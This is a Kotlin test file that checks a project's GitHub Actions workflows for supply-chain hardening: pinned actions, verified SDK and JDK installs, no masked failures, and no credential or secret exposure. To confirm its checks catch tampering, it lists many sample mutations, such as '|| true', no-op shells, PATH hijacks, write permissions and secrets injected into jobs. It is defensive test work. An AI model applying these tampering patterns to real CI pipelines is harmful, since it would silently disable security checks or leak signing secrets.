        """sha256sum Clavero-sin-firmar.apk | tee Clavero-sin-firmar.apk.sha256""",
        // What is copied is checked right after, as a whole.
        """tar -C nucleo --exclude=./target -cf - . | tar -C "${'$'}dir/nucleo" -xf -""",
        "suma=\"\$(sha256sum < \"\$dir/nucleo/terceros/twofish-tablas/Cargo.toml\" | cut -d ' ' -f 1)\"",
        // Only for the summary: this and the next ones.
        """paquetes() { awk '/^name = /{n=${'$'}3} /^version = /{print n" "${'$'}3}' | tr -d '"' | sort; }""",
        "echo \"La base no tiene \\`nucleo/Cargo.lock\\`: todo es nuevo (\$(paquetes < nucleo/Cargo.lock | wc -l) crates).\"",
        "git show \"\$BASE:nucleo/Cargo.lock\" | paquetes > \"\$RUNNER_TEMP/antes.txt\"",
        "echo \"Entran: \$(comm -13 \"\$RUNNER_TEMP/antes.txt\" \"\$RUNNER_TEMP/ahora.txt\" | tr '\\n' ',' | sed 's/,\$//')\"",
        "echo \"Salen: \$(comm -23 \"\$RUNNER_TEMP/antes.txt\" \"\$RUNNER_TEMP/ahora.txt\" | tr '\\n' ',' | sed 's/,\$//')\"",
    )

    /** The pipes of a step before its `set -o pipefail`: the shell of a `run:` only looks at the last command of each. */
    private fun hiddenByAPipe(step: List<String>): List<String> = step.takeWhile { it != "set -o pipefail" && it != "set -euo pipefail" }.filter { l ->
        val bare = l.replace(Regex("""\$\{[^}]*\}|'[^']*'|(?<=^|\s)"[^"$]*"(?=[\s;]|$)"""), "")
        !Regex("""^[\w-]+: \|$""").matches(l) && Regex("""(?<!\|)\|(?!\|)""").containsMatchIn(bare) && !l.endsWith("| sha256sum --check --strict") && l !in forgivenPipes
    }

    /** The weekly workflow of the advisories: when it runs, and the same versions and commands as the job nucleo. */
    private fun advisories(y: String): List<String> {
        val problems = mutableListOf<String>()
        val code = lines(y)
        val on = code.map { it.second.trimEnd() }.dropWhile { it != "on:" }.drop(1).takeWhile { it.startsWith(" ") }
        if (on.size != 3 || on[0] != "  schedule:" || on[2] != "  workflow_dispatch:") problems += "on: $on"
        // Once a week, at a minute that is not the start of an hour (GitHub's documentation: high load).
        if (!Regex("""    - cron: "([1-9]|[1-5][0-9]) ([0-9]|1[0-9]|2[0-3]) \* \* [0-6]"""").matches(on.getOrElse(1) { "" })) problems += "cron: ${on.getOrNull(1)}"
        if (code.mapNotNull { it.first }.toSet() != setOf("avisos", "osv")) problems += "jobs"
        // RA-7: what is around the steps, exact: a `defaults`, an `env`, a container, another runner or another commit in the
        // checkout would leave the steps below as they are and check nothing.
        val top = code.map { it.second.trimEnd() }.filterNot { it.startsWith(" ") }
        if (top != listOf("name: Security advisories", "on:", "permissions:", "jobs:")) problems += "top keys: $top"
        val job = code.filter { it.first == "avisos" }.map { it.second.trimEnd() }
        val around = job.filterNot { it.startsWith("      ") }
        if (around != listOf("  avisos:", "    runs-on: ubuntu-latest", "    timeout-minutes: 45", "    steps:")) problems += "job: $around"
        val before = job.takeWhile { it != "      - name: Install the toolchain and the tools" }.drop(4)
        val checkout = lines(yaml).first { "uses: actions/checkout@" in it.second }.second.trimEnd()
        if (before != listOf(checkout, "        with:", "          persist-credentials: false")) problems += "checkout: $before"
        fun commands(yy: String, job: String, name: String) = step(yy, job, name)?.drop(1)?.map { it.trim() }
        val install = commands(y, "avisos", "Install the toolchain and the tools").orEmpty()
        val ofNucleo = commands(yaml, "nucleo", "Install the toolchains and the tools")!!
        val wanted = ofNucleo.filter { it == "run: |" || it == "(cd nucleo && rustup toolchain install)" || "cargo-deny" in it || "cargo-audit" in it }
        if (wanted.size != 4 || install != wanted) problems += "install: $install"
        if (commands(y, "avisos", "Advisories (cargo-deny)") != listOf("working-directory: nucleo", "run: cargo deny --locked check advisories")) problems += "cargo-deny"
        for (name in listOf("Advisories, with the development dependencies too (cargo-deny)", "Advisories (cargo-audit)")) {
            val expected = commands(yaml, "nucleo", name)
            if (expected == null || commands(y, "avisos", name) != expected) problems += name
        }
        val steps = job.filter { it.startsWith("      - ") }
        if (steps.size != 5) problems += "steps: $steps"
        // 3.0, task P.9: what cargo-deny does not see, the Gradle modules and the actions. Its lines and no others.
        val osv = code.filter { it.first == "osv" }.map { it.second.trimEnd() }
        val expected = listOf("  osv:", "    runs-on: ubuntu-latest", "    timeout-minutes: 15", "    steps:", checkout, "        with:", "          persist-credentials: false") +
            listOf("      - name: Advisories of the Gradle modules and of the actions (OSV)", "        run: python3 -I scripts/avisos-osv.py")
        if (osv != expected) problems += "osv: $osv"
        return problems
    }

    /** Task P.9: avisos-osv.py trusts the `# vX.Y.Z` of each action; with only `# v4`, an advisory of 4.0.0 would count for 4.3.0. */
    @Test fun eachActionSaysItsExactVersion() {
        fun without(y: String) = y.lines().filter { Regex("""^\s*(- )?uses:""").containsMatchIn(it) && !Regex("""@[0-9a-f]{40} # v\d+\.\d+\.\d+$""").containsMatchIn(it) }
        for ((name, y) in workflows) assertEquals(name, emptyList<String>(), without(y))
        assertTrue(without(yaml.replaceFirst(Regex("""# v4\.3\.0"""), "# v4")).isNotEmpty())
        // One commit is one version, in every place.
        val versions = workflows.values.flatMap { Regex("""uses: (\S+) # (\S+)""").findAll(it).map { m -> m.groupValues[1] to m.groupValues[2] } }.toSet()
        assertEquals(versions.map { it.first }.toSet().size, versions.size)
    }

    @Test fun theOtherWorkflowOnlyReadsTheAdvisoriesOnceAWeek() {
        assertEquals(setOf("build-apk.yml", "avisos.yml"), workflows.keys)
        for ((name, y) in workflows - "build-apk.yml") assertEquals(name, emptyList<String>(), otherWorkflow(y))
        val avisos = workflows.getValue("avisos.yml")
        assertEquals(emptyList<String>(), advisories(avisos))
        fun altered(from: String, to: String): String {
            assertTrue(from, from in avisos)
            return avisos.replaceFirst(from, to)
        }
        for ((from, to) in listOf(
            "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1" to "actions/checkout@v7",
            "contents: read" to "contents: write",
            "    steps:\n" to "    permissions:\n      contents: \"write\"\n    steps:\n",
            "    steps:\n" to "    permissions:\n      contents: 'write'\n    steps:\n",
            "persist-credentials: false" to "persist-credentials: true",
            "    runs-on: ubuntu-latest\n" to "    runs-on: ubuntu-latest\n    environment: firma\n",
            "run: cargo audit" to "run: cargo audit || true",
            "  workflow_dispatch:\n" to "  workflow_dispatch:\n  pull_request:\n",
        )) assertTrue(from, otherWorkflow(altered(from, to)).isNotEmpty())
        for ((from, to) in listOf(
            "\"43 4 * * 3\"" to "\"0 4 * * 3\"",
            "\"43 4 * * 3\"" to "\"43 4 1 * *\"",
            "  workflow_dispatch:\n" to "  workflow_dispatch:\n  push:\n",
            "cargo-deny --version 0.22.3" to "cargo-deny --version 0.22.2",
            "cargo-audit --version 0.23.0 --locked" to "cargo-audit --version 0.23.0",
            "run: cargo deny --locked check advisories" to "run: cargo deny check licenses",
            "          grep -qx 'exclude-dev = false' \"\$RUNNER_TEMP/deny-dev.toml\"\n" to "",
            "run: cargo audit" to "run: cargo audit --version",
            // RA-7: what is around the steps. The first two make every command «true».
            "permissions:\n" to "defaults:\n  run:\n    shell: \"true {0}\"\n\npermissions:\n",
            "    steps:\n" to "    defaults:\n      run:\n        shell: \"true {0}\"\n    steps:\n",
            "permissions:\n" to "env:\n  PATH: /tmp\n\npermissions:\n",
            "    steps:\n" to "    env:\n      PATH: /tmp\n    steps:\n",
            "    steps:\n" to "    container: debian\n    steps:\n",
            "    steps:\n" to "    strategy:\n      matrix:\n        x: []\n    steps:\n",
            "runs-on: ubuntu-latest" to "runs-on: self-hosted",
            "          persist-credentials: false\n" to "          persist-credentials: false\n          ref: v2.1.2\n",
        )) assertTrue("$from -> $to", advisories(altered(from, to)).isNotEmpty())
        // Task P.9: the job osv, its own lines.
        val osv = avisos.indexOf("\n  osv:\n")
        for ((from, to) in listOf(
            "run: python3 -I scripts/avisos-osv.py" to "run: python3 -I scripts/avisos-osv.py || true",
            "run: python3 -I scripts/avisos-osv.py" to "run: python3 scripts/avisos-osv.py",
            "run: python3 -I scripts/avisos-osv.py" to "run: python3 -I scripts/avisos-osv.py --exceptions /dev/null",
            "run: python3 -I scripts/avisos-osv.py" to "env:\n          X: \${{ secrets.X }}\n        run: python3 -I scripts/avisos-osv.py",
            "      - name: Advisories of" to "      - uses: actions/setup-java@d1374f8ac74474200d16ef8ecee22c7ae7a51880 # v6.3.0\n\n      - name: Advisories of",
            "persist-credentials: false" to "persist-credentials: true", "          persist-credentials: false\n" to "          persist-credentials: false\n          ref: v2.1.2\n",
            "    steps:\n" to "    if: false\n    steps:\n", "    steps:\n" to "    needs: [avisos]\n    steps:\n", "    steps:\n" to "    continue-on-error: true\n    steps:\n",
        )) {
            assertTrue(from, osv > 0 && avisos.indexOf(from, osv) > 0)
            assertTrue("$from -> $to", advisories(avisos.substring(0, osv) + avisos.substring(osv).replaceFirst(from, to)).isNotEmpty())
        }
        assertTrue(advisories(avisos.substring(0, osv + 1)).isNotEmpty())
        // The same after the steps, where YAML also takes it.
        assertTrue(advisories(avisos.trimEnd() + "\n    defaults:\n      run:\n        shell: \"true {0}\"\n").isNotEmpty())
    }

    /** RA-9 (branch review of part 1 of 3.0): the jobs the signing waits for cannot pass with something in them failed. */
    @Test fun nothingInTheJobsBeforeTheSigningHidesAFailure() {
        assertEquals(emptyList<String>(), hiddenFailures(yaml))
        for ((from, to) in listOf(
            ":app:checkCrateLicenses --no-daemon\n" to ":app:checkCrateLicenses --no-daemon || true\n", "cargo fmt --check\n" to "cargo fmt --check || :\n",
            "auto-download=false\n" to "auto-download=false || true\n", "          abis=\"\$(ls" to "          set +e\n          abis=\"\$(ls",
            "auto-download=false\n" to "auto-download=false | cat\n", "auto-download=false\n" to "auto-download=false &\n", "          abis=\"\$(ls" to "          set +o errexit\n          abis=\"\$(ls",
            "          abis=\"\$(ls" to "          set -x +e\n          abis=\"\$(ls",
        )) {
            assertTrue(from, from in yaml)
            assertTrue(to, hiddenFailures(yaml.replaceFirst(from, to)).isNotEmpty())
        }
        for (job in listOf("build", "nucleo", "misma-so", "miri", "jvm-check")) {
            val at = yaml.indexOf("\n  $job:\n") + 1
            fun altered(from: String, to: String) = yaml.substring(0, at) + yaml.substring(at).replaceFirst(from, to)
            val head = "  $job:\n"
            for ((from, to) in listOf(
                head to "$head    continue-on-error: true\n",
                head to "$head    \"continue-on-error\": true\n",
                head to "$head    defaults:\n      run:\n        shell: \"true {0}\"\n",
                "      - " to "      - continue-on-error: true\n        ",
                "      - " to "      - if: false\n        ", "      - " to "      - \"if\": false\n        ", "      - " to "      - shell: bash {0}\n        ", head to "$head    if: false\n",
            )) {
                val copy = altered(from, to)
                assertTrue(copy != yaml)
                assertTrue("$job: $to", hiddenFailures(copy).isNotEmpty())
            }
        }
        assertTrue(hiddenFailures(yaml.replaceFirst("\npermissions:\n", "\ndefaults:\n  run:\n    shell: \"true {0}\"\n\npermissions:\n")).isNotEmpty())
    }

    @Test fun signingSecretsOnlyInTrustedRuns() = assertEquals(emptyList<String>(), secrets(yaml))

    @Test fun theUploadCertificateIsChecked() = assertEquals(emptyList<String>(), certificate(yaml, publicar))

    private val checkManifest = File(repo, "scripts/check-manifest.sh").readText()

    /**
     * 3.0, task P.3 (AD-11): what compiles the APK takes the SDK, the build-tools and the NDK from scripts/android-sdk.sh,
     * which checks each SHA-256 of sdk-versions.properties, before any Gradle or cargo-ndk, and nothing after that points
     * to another SDK. The runner brings ANDROID_SDK_ROOT set, and AGP refuses two different paths. sdkmanager is left only
     * in scripts/emulador/arrancar.sh. Any Gradle but jvm-check's builds the app, whatever its options and tasks (H-2 of the
     * review), and [anotherSdk] refuses the other ways of choosing an SDK.
     */
    private val sdkJobs = listOf("build", "reproducible", "nucleo", "prueba-abort", "prueba-campo", "canario")
    private val sdkStepName = "Install the Android SDK and NDK, each with its SHA-256"
    private val sdkStep = """
        run: |
        sdk="@RUNNER_TEMP/android-sdk"
        bash scripts/android-sdk.sh "@sdk"
        {
        echo "ANDROID_HOME=@sdk"
        echo "ANDROID_SDK_ROOT=@sdk"
        echo "ANDROID_NDK_HOME=@sdk/ndk/@NDK@"
        } >> "@GITHUB_ENV"
    """.trimIndent()

    private fun buildsTheApp(l: String): Boolean =
        Regex("""\bgradlew?\b(?![/.-])|\bcargo\s+ndk\b""").containsMatchIn(l.replace("./gradlew -p jvm-check ", ""))

    /** H-1 and H-2: local.properties also tells AGP where the SDK is, and no command changes what gradle.properties says. */
    private fun anotherSdk(y: String): List<String> =
        listOf("sdkDownload", "local.properties", "sdk.dir").filter { bad -> lines(y).any { (_, l) -> bad in l } }

    /** H-1: with an accepted licence, AGP downloads by itself what the SDK lacks, with no SHA-256. The last value would win. */
    private fun sdkDownload(properties: String): List<String> =
        properties.lines().filter { !it.trimStart().startsWith("#") && "sdkDownload" in it }

    @Test fun agpNeverDownloadsAPartOfTheSdk() {
        val properties = File(repo, "gradle.properties").readText()
        val only = listOf("android.builder.sdkDownload=false")
        assertEquals(only, sdkDownload(properties))
        for (copy in listOf(
            properties.replace("android.builder.sdkDownload=false\n", ""), properties.replace("sdkDownload=false", "sdkDownload=true"),
            properties.replace("android.builder.sdkDownload", "#android.builder.sdkDownload"), properties + "\nandroid.builder.sdkDownload=true\n",
        )) assertTrue(sdkDownload(copy) != only)
        for ((name, y) in workflows) assertEquals(name, emptyList<String>(), anotherSdk(y))
    }

    private fun pinnedSdk(y: String): List<String> {
        val problems = anotherSdk(y).toMutableList()
        val code = lines(y)
        if (code.any { (_, l) -> "sdkmanager" in l }) problems += "sdkmanager in the workflow"
        val ndk = Regex("""(?m)^ndk=(\S+)$""").find(File(repo, "sdk-versions.properties").takeIf { it.isFile }?.readText().orEmpty())?.groupValues?.get(1)
        val buildTools = Regex("""(?m)^buildTools=(\S+)$""").find(File(repo, "sdk-versions.properties").takeIf { it.isFile }?.readText().orEmpty())?.groupValues?.get(1)
        val used = code.flatMap { (_, l) -> Regex("""build-tools"?/([^/"\s]*)""").findAll(l).map { it.groupValues[1] } }.toSet()
        if (used != setOf(buildTools)) problems += "build-tools used by the workflow: $used"
        val expected = sdkStep.replace("@NDK@", ndk.orEmpty()).replace("@", "${'$'}").lines()
        for (job in sdkJobs) {
            val found = step(y, job, sdkStepName)?.drop(1)?.map { it.trim() }
            if (found != expected) problems += "$job installs the SDK with: $found"
            val steps = code.filter { it.first == job }.map { it.second.trim() }
            val at = steps.indexOf("- name: $sdkStepName")
            val first = steps.indexOfFirst(::buildsTheApp)
            if (first in 0 until at) problems += "$job builds before it installs the SDK"
            val names = Regex("""\b(ANDROID_HOME|ANDROID_SDK_ROOT|ANDROID_NDK_HOME)[=:]""")
            val sets = steps.count { names.containsMatchIn(it) }
            if (sets != 3) problems += "$job sets the SDK or the NDK $sets times"
        }
        // A job that is not of the list and builds the app would do it with the runner's SDK.
        val others = code.filter { (j, l) -> j !in sdkJobs && buildsTheApp(l) }.map { it.first }.toSet()
        if (others.isNotEmpty()) problems += "jobs that build with the runner's SDK: $others"
        if (code.any { (j, l) -> (j == null) && "ANDROID_" in l }) problems += "the whole workflow sets an ANDROID_ variable"
        return problems
    }

    @Test fun whatCompilesTheAppUsesThePinnedSdk() {
        assertEquals(emptyList<String>(), pinnedSdk(yaml))
        for (job in sdkJobs) {
            val at = yaml.indexOf("\n  $job:\n")
            for ((from, to) in listOf(
                "- name: $sdkStepName\n" to "- name: Other\n",
                "bash scripts/android-sdk.sh \"\$sdk\"" to "bash scripts/android-sdk.sh \"\$sdk\" || true",
                "bash scripts/android-sdk.sh \"\$sdk\"" to "yes | \"\$ANDROID_HOME/cmdline-tools/latest/bin/sdkmanager\" \"platforms;android-37.0\"",
                "            echo \"ANDROID_SDK_ROOT=\$sdk\"\n" to "",
                "- name: $sdkStepName\n" to "- name: Before\n        run: ./gradlew :app:cargoAndroid\n\n      - name: $sdkStepName\n",
                "- name: $sdkStepName\n" to "- name: Before\n        run: ./gradlew --no-daemon cargoAndroid\n\n      - name: $sdkStepName\n",
                "- name: $sdkStepName\n" to "- name: Before\n        run: echo \"sdk.dir=/usr/local/lib/android/sdk\" > local.properties\n\n      - name: $sdkStepName\n",
                "- name: $sdkStepName\n" to "- name: Before\n        run: echo \"android.builder.sdkDownload=true\" >> gradle.properties\n\n      - name: $sdkStepName\n",
                "- name: $sdkStepName\n" to "- name: Before\n        run: echo \"ANDROID_HOME=/usr/local/lib/android/sdk\" >> \"\$GITHUB_ENV\"\n\n      - name: $sdkStepName\n",
            )) {
                assertTrue("$job: $from", yaml.indexOf(from, at) >= 0)
                assertTrue("$job: $to", pinnedSdk(yaml.substring(0, at) + yaml.substring(at).replaceFirst(from, to)).isNotEmpty())
            }
        }
        val buildTools = "build_tools=\"\$ANDROID_HOME/build-tools/37.0.0\""
        assertTrue(buildTools in yaml)
        assertTrue(pinnedSdk(yaml.replaceFirst(buildTools, "build_tools=\"\$(ls -d \"\$ANDROID_HOME\"/build-tools/*/ | tail -n 1)\"")).isNotEmpty())
        val jvm = "\n  jvm-check:\n"
        assertTrue(jvm in yaml)
        for (run in listOf(
            "./gradlew :app:assembleRelease", "./gradlew assembleRelease", "./gradlew --no-daemon :app:assembleRelease", "gradle assembleRelease",
            "./gradlew -p jvm-check test && ./gradlew assembleRelease", "cargo ndk build",
        )) assertTrue(run, pinnedSdk(yaml.replaceFirst(jvm, "\n  otro:\n    steps:\n      - run: $run\n$jvm")).isNotEmpty())
    }

    /**
     * 3.0, part P: twice on 22-12-2026 a job failed because the plugin portal did not give a plugin that the other jobs of the
     * same run did get. The jobs that load the plugins of the app get them first, in a step that may try again (ComplementosTest: only
     * a download, and only `help`), right after the SDK. Nothing else in the workflow tries anything again.
     */
    private val pluginStep = listOf("- name: Get the Gradle plugins (only a failed download is tried again)", "run: bash scripts/gradle-complementos.sh")

    private fun plugins(y: String): List<String> {
        val problems = mutableListOf<String>()
        for (job in listOf("build", "prueba-abort", "prueba-campo", "canario")) {
            val steps = steps(y, job)
            if (steps.getOrNull(steps.indexOfFirst { it.first() == "- name: $sdkStepName" } + 1) != pluginStep) problems += "$job does not get the plugins right after the SDK"
        }
        val code = lines(y).map { it.second.trim() }
        if (code.count { "gradle-complementos" in it } != 4) problems += "gradle-complementos.sh, somewhere else"
        // --retry of curl, in the emulator's scripts, is not here.
        problems += code.filter { Regex("""\bretry|\bretries|\bwhile\b|\buntil\b|repository\.max\.tentatives""").containsMatchIn(it) }
        return problems
    }

    @Test fun onlyTheDownloadOfThePluginsIsTriedAgain() {
        assertEquals(emptyList<String>(), plugins(yaml))
        val step = "        run: bash scripts/gradle-complementos.sh\n"
        assertTrue(step in yaml)
        for (to in listOf("", "$step        continue-on-error: true\n", step.trimEnd() + " || true\n", step.trimEnd() + " :app:testDebugUnitTest\n")) {
            assertTrue(to, plugins(yaml.replaceFirst(step, to)).isNotEmpty())
        }
        val tests = "        run: ./gradlew :app:testDebugUnitTest"
        assertTrue(tests in yaml)
        assertTrue(plugins(yaml.replaceFirst(tests, "        run: until ./gradlew :app:testDebugUnitTest")).isNotEmpty())
    }

    /** The steps of [job], each one with its lines without the indent, named or not. */
    private fun steps(y: String, job: String): List<List<String>> {
        val steps = mutableListOf<MutableList<String>>()
        for (l in lines(y).filter { it.first == job }.map { it.second }) {
            if (l.startsWith("      - ")) steps += mutableListOf(l.trim()) else if (l.startsWith("       ")) steps.lastOrNull()?.add(l.trim())
        }
        return steps
    }

    private val jdkStep = listOf("- name: Install the JDK, with its SHA-256", "run: bash scripts/jdk.sh \"\$RUNNER_TEMP/jdk\"")

    /** P6-3 of the review of P.6: the published APK is compiled with one exact JDK, whatever image each job gets. */
    private val exactJdk = "21.0.13.1+2"

    /** By name: the tools that are Java, and java itself as a word or as bin/java, not the folder or the package of the sources. */
    private val runsJava = Regex(
        """\./gradlew\b|\b(?:keytool|jarsigner|apksigner|sdkmanager|avdmanager|apkanalyzer|bundletool|d8|javac|jshell|jlink|jpackage)\b""" +
            """|(?:(?<![\w./$-])|\bbin/)(?:java|jar|gradle)(?![\w./-])""",
    )

    /** Its lines and no other; its id, only where a condition uses it ([stepsWithoutId]). */
    private fun isJdk(step: List<String>) = step - "id: jdk" == jdkStep

    private val statusFunction = Regex("""\b(?:always|failure|cancelled|success)\s*\(""", RegexOption.IGNORE_CASE)
    private val goesOnAfter = Regex("""^(?:- )?if: \$\{\{ !cancelled\(\) && steps\.([\w-]+)\.outcome == 'success' }}$""")

    /** N-3: reproducir.sh with another JDK is for the gate of the tag (R72), by hand. */
    private fun otherJdk(y: String): List<String> = lines(y).map { it.second }.filter { "otro-jdk" in it }

    /**
     * B-1 of the review of the JDK: a step with cancelled(), always() or failure(), or with success() and an «or», runs although
     * the one of the JDK failed, and then Java is the runner's. Only `!cancelled()` and the success of the step of the JDK, or of a later one that did not run without it.
     */
    private fun goesOnWithoutTheJdk(steps: List<List<String>>, runs: (List<String>) -> Boolean): List<String> {
        val at = steps.indexOfFirst(::isJdk)
        val after = mutableSetOf<String>()
        if ("id: jdk" in steps.getOrNull(at).orEmpty()) after += "jdk"
        return steps.drop(at + 1).mapNotNull { s ->
            val status = s.filter { statusFunction.containsMatchIn(it) }
            val good = status.isEmpty() || status.size == 1 && goesOnAfter.find(status.single())?.groupValues?.get(1) in after
            if (good) s.firstNotNullOfOrNull { Regex("""^(?:- )?id: ([\w-]+)$""").find(it) }?.let { after += it.groupValues[1] }
            if (good || !runs(s)) null else "${s.first()} goes on without the JDK: $status"
        }
    }

    /** I-1: what the steps leave to the next ones. No PATH, and in the environment only these two names and the SDK of [sdkStep]. */
    private fun leavesAnotherJava(job: String, s: List<String>): List<String> = s.filter { l ->
        "GITHUB_PATH" in l ||
            "GITHUB_ENV" in l && !(job in sdkJobs && s.first() == "- name: $sdkStepName") &&
            !Regex("""^echo "(?:ANDROID_HOME|NUCLEO_RUSTFLAGS)=[^"]*" >> "\${'$'}GITHUB_ENV"$""").matches(l)
    }

    private val gradleFolders = listOf("", "gradle/", "app/", "jvm-check/", "jvm-check/gradle/")

    /** I-1 and I-2: no file tells Gradle to run with another JDK, nor to look for one or download it. Read as Gradle does, escapes included. */
    private fun jdkOfGradle(files: Map<String, String>): List<String> {
        val expected = mapOf(
            "gradle.properties" to mapOf("org.gradle.java.installations.auto-detect" to "false", "org.gradle.java.installations.auto-download" to "false"),
            "jvm-check/gradle.properties" to mapOf("org.gradle.java.installations.auto-download" to "false"),
        )
        return files.keys.filter { it.endsWith("gradle-daemon-jvm.properties") } + (files.keys.filter { it.endsWith("gradle.properties") } + expected.keys).toSet().mapNotNull { f ->
            val found = java.util.Properties().apply { load(files[f].orEmpty().reader()) }.entries.associate { "${it.key}" to "${it.value}" }.filterKeys { it.startsWith("org.gradle.java.") }
            if (found == expected[f].orEmpty()) null else "$f: $found"
        }
    }

    @Test fun noFileGivesGradleAnotherJdk() {
        val files = gradleFolders.flatMap { d -> listOf("gradle.properties", "gradle-daemon-jvm.properties").map { d + it } }.filter { File(repo, it).isFile }.associateWith { File(repo, it).readText() }
        assertEquals(emptyList<String>(), jdkOfGradle(files))
        for (f in listOf("gradle.properties", "jvm-check/gradle.properties")) for (bad in listOf(
            "org.gradle.java.home=/usr/lib/jvm/x", "org.gradle.java.home : /x", "org.gradle.java.\\u0068ome=/x", "org.gradle.java.installations.paths=/x",
            "org.gradle.java.installations.auto-download=true", "org.gradle.java.installations.fromEnv=JAVA_HOME_17_X64",
        )) assertTrue("$f $bad", jdkOfGradle(files + (f to files.getValue(f) + "\n$bad\n")).isNotEmpty())
        for (f in listOf("gradle", "jvm-check/gradle")) assertTrue(f, jdkOfGradle(files + ("$f/gradle-daemon-jvm.properties" to "toolchainVersion=21\n")).isNotEmpty())
        for ((f, text) in files) for (l in text.lines().filter { it.startsWith("org.gradle.java.") }) assertTrue("$f $l", jdkOfGradle(files + (f to text.replace(l, ""))).isNotEmpty())
    }

    /** The scripts that run Java, by themselves or through another one. apksigner, sdkmanager and avdmanager are Java too. */
    private val javaScripts: Set<String> by lazy {
        val code = File(repo, "scripts").walkTopDown().filter { it.extension in setOf("sh", "py") && it.name != "jdk.sh" }
            .associate { f -> f.name to f.readLines().filter { !it.trimStart().startsWith("#") }.joinToString("\n") }
        val found = code.filterValues { runsJava.containsMatchIn(it) }.keys.toMutableSet()
        while (found.addAll(code.filterValues { text -> found.any { it in text } }.keys)) Unit
        found
    }

    private val withoutJava = setOf("puerta", "publicar", "dependency-metadata", "nucleo", "misma-so", "miri")

    /**
     * R72 and R74 of the director: one JDK, the one of sdk-versions.properties, checked with its SHA-256 by scripts/jdk.sh, in every
     * job that runs Java, before it does, also where apksigner signs with the key: never the one of the runner, which nobody
     * checks, nor setup-java, which believes the sum of Adoptium's own API. The step is these lines and no other, once. jvm-check
     * asks for a toolchain: Gradle does not look for others in the machine. build and reproducible say the exact one.
     */
    private fun jdk(y: String): List<String> {
        val problems = mutableListOf<String>()
        val code = lines(y).map { it.first to it.second.trim() }
        for ((job, l) in code) {
            if (Regex("setup-java|java-version|/usr/lib/jvm|JAVA_HOME|org\\.gradle\\.java\\.home|installations\\.paths").containsMatchIn(l.replace("-Porg.gradle.java.installations.fromEnv=JAVA_HOME_21_X64", ""))) problems += "$job: $l"
            // N-2: in a step, in the `env:` of the job or in the one of the workflow.
            if (job !in withoutJava && Regex("""\bPATH["']?\s*[=:]|\b(?:GRADLE|_?JAVA|JAVA_TOOL|JDK_JAVA)_OPT(?:S|IONS)\b""").containsMatchIn(l)) problems += "$job, another Java: $l"
            if ("gradlew -p jvm-check" in l && "-Porg.gradle.java.installations.auto-detect=false -Porg.gradle.java.installations.auto-download=false" !in l) problems += "$job looks for a JDK in the machine"
        }
        for (job in code.mapNotNull { it.first }.toSet()) {
            val steps = steps(y, job)
            val runs = { s: List<String> -> !isJdk(s) && s.any { l -> runsJava.containsMatchIn(l) || javaScripts.any { it in l } } }
            val java = steps.indexOfFirst(runs)
            for (s in steps) leavesAnotherJava(job, s).forEach { problems += "$job leaves another Java: $it" }
            val ours = steps.withIndex().filter { (_, s) -> s.any { "jdk.sh" in it } }
            if (java < 0) {
                if (ours.isNotEmpty()) problems += "$job installs a JDK and does not use it"
                if (y == yaml && job !in withoutJava) problems += "$job does not run Java any more"
            } else if (ours.size != 1 || !isJdk(ours.single().value) || ours.single().index > java) {
                problems += "$job runs Java with the runner's: ${ours.map { it.value }}"
            } else {
                goesOnWithoutTheJdk(steps, runs).forEach { problems += "$job, $it" }
            }
        }
        otherJdk(y).forEach { problems += "another JDK: $it" }
        for (job in listOf("build", "reproducible")) {
            if (step(y, job, "The exact JDK")?.map { it.trim() } != listOf("- name: The exact JDK", "run: |", "java -version", "java -version 2>> \"\$GITHUB_STEP_SUMMARY\"")) problems += "$job does not say its JDK"
        }
        return problems
    }

    @Test fun everyJavaIsTheOneWithTheSha256() {
        for ((name, y) in workflows) if (y != yaml) assertTrue(name, lines(y).none { (_, l) -> "java-version" in l || "setup-java" in l || runsJava.containsMatchIn(l) || javaScripts.any { it in l } })
        assertTrue("$javaScripts", javaScripts.containsAll(listOf("firmar.sh", "ensayo-firma.sh", "comprobar-firma.py", "comprobar-publicada.sh", "ensayo-publicar.py", "reproducir.sh", "arrancar.sh", "fa0-08.sh")))
        assertEquals(emptyList<String>(), jdk(yaml))
        val jobs = lines(yaml).mapNotNull { it.first }.toSet() - withoutJava
        assertTrue("$jobs", jobs.containsAll(listOf("firma", "ensayo-firma", "comprobar-firma", "comprobar-publicada", "medidas-arm64", "emulador", "emulador-16k", "emulador-subida", "emulador-campo")))
        val setupJava = "      - uses: actions/setup-java@d1374f8ac74474200d16ef8ecee22c7ae7a51880\n        with:\n          distribution: temurin\n          java-version: 21\n"
        val run = "        run: bash scripts/jdk.sh \"\$RUNNER_TEMP/jdk\"\n"
        for (job in jobs) {
            val at = yaml.indexOf("\n  $job:\n")
            val name = "      - name: Install the JDK, with its SHA-256\n" + if (job == "emulador" || job == "emulador-canario") "        id: jdk\n" else ""
            fun refused(from: String, to: String) {
                val rest = yaml.substring(at).also { assertTrue("$job: $from", from in it.drop(1).split(Regex("""\n  [a-z0-9-]+:\n""")).first()) }
                assertTrue("$job: $to", jdk(yaml.substring(0, at) + rest.replaceFirst(from, to)).isNotEmpty())
            }
            refused(name + run, "")
            refused(name + run, setupJava)
            refused(name + run, name + run + "\n" + setupJava)
            refused(name + run, "$name        if: false\n$run")
            refused(name + run, "$name        continue-on-error: true\n$run")
            refused(name + run, name + run.replace("\n", " || true\n"))
            refused(name + run, "      - run: bash scripts/publicar/firmar.sh a b\n\n" + name + run)
            refused(name + run, name + run + "\n      - run: echo \"JAVA_HOME=/usr/lib/jvm/temurin-25-jdk-amd64\" >> \"\$GITHUB_ENV\"\n")
            for (bad in listOf(
                "echo /opt/otro/bin >> \"\$GITHUB_PATH\"", "echo \"PATH=/opt/otro/bin:/usr/bin\" >> \"\$GITHUB_ENV\"", "printf 'ANDROID_HOME=x\\nX=y\\n' >> \"\$GITHUB_ENV\"",
                "PATH=/opt/otro/bin:/usr/bin ./gradlew help", "./gradlew help -Dorg.gradle.java.home=/opt/otro",
            )) refused(name + run, name + run + "\n      - run: $bad\n")
            // B-1: Java although the step of the JDK failed.
            for (bad in listOf(
                "!cancelled()", "always()", "failure()", "Always ()", "!cancelled() || steps.jdk.outcome == 'success'", "!cancelled() && steps.jdk.outcome != 'success'",
                "!cancelled() && steps.jdk.conclusion == 'success'", "!cancelled() && steps.otro.outcome == 'success'",
            )) refused(name + run, name + run + "\n      - if: ${'$'}{{ $bad }}\n        run: bash scripts/publicar/firmar.sh a b\n")
            refused(name + run, name + run + "\n      - name: Otro\n        id: otro\n        if: always()\n        run: true\n\n      - if: ${'$'}{{ !cancelled() && steps.otro.outcome == 'success' }}\n        run: java -jar x.jar\n")
        }
